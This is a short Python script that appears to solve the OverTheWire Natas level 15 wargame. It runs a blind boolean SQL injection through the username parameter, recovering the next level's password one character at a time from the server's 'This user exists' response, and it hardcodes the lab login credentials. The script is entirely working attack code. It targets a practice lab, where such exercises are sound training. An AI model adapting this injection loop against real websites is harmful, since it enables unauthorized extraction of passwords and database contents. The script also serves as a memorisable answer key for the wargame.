import requests

target = 'http://natas15.natas.labs.overthewire.org'
charset_1 = "03569acehijmnpqtwBEHINORW"

password = ""
while len(password) != 32:
	for c in charset_1:
		t = password + c
		username = ('natas16" AND password LIKE BINARY "' + t +'%" "')
		r = requests.get(target,
			auth=('natas15','AwWj0w5cvxrZiONgZ9J5stNVkmxdk39J'),
			params={"username": username}
		)
		if "This user exists" in r.text:
			print ('PASS: ' + t.ljust(32, '*'))
			password = t
			break
